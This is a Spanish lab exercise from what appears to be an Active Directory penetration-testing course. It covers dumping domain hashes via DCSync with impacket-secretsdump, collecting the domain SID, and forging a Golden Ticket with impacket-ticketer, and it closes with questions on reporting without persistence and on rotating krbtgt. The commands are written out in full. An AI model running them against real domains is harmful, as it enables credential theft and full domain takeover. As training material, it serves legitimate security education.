# 🏋️ Ejercicio 03: DCSync y Golden Ticket

**Tiempo:** 55 min · **Blanco:** laboratorio AD donde llegues a Domain Admin

> ⚖️ Demuestra el dominio; no instales persistencia real.

---

## 🎯 Objetivo

Volcar los hashes del dominio y fabricar un Golden Ticket.

## Paso 1: DCSync

Con una cuenta con derechos de replicación (Domain Admin o similar):

```bash
impacket-secretsdump empresa.local/administrador:clave@DC_IP
# dirigido a krbtgt
impacket-secretsdump -just-dc-user krbtgt empresa.local/administrador@DC_IP
```

**Responde:**
- ¿Obtuviste el hash de krbtgt? ¿Y los de otros usuarios?

## Paso 2: Datos para el Golden Ticket

Necesitas el hash de krbtgt y el SID del dominio:

```bash
nxc smb DC_IP -u administrador -p clave | grep -i sid
# o lookupsid
impacket-lookupsid empresa.local/administrador:clave@DC_IP
```

**Responde:**
- ¿Cuál es el SID del dominio?

## Paso 3: Fabricar el Golden Ticket

```bash
impacket-ticketer -nthash <hash_krbtgt> -domain-sid <SID> -domain empresa.local administrador
export KRB5CCNAME=administrador.ccache
```

**Responde:**
- ¿Pudiste usar el ticket para acceder al DC como administrador?

## Paso 4: Demostrar, no abusar

**Responde:**
- ¿Cómo demuestras el compromiso del dominio en un informe sin dejar persistencia?

## Paso 5: Remediación

**Responde:**
- ¿Por qué se rota krbtgt dos veces tras un compromiso?

---

## ✅ Al terminar

- [ ] Volqué hashes con DCSync
- [ ] Fabriqué un Golden Ticket
- [ ] Entiendo cómo demostrar sin abusar

[← Movimiento lateral](02-movimiento-lateral.md) · [Siguiente: Defensa →](04-defensa-informe.md)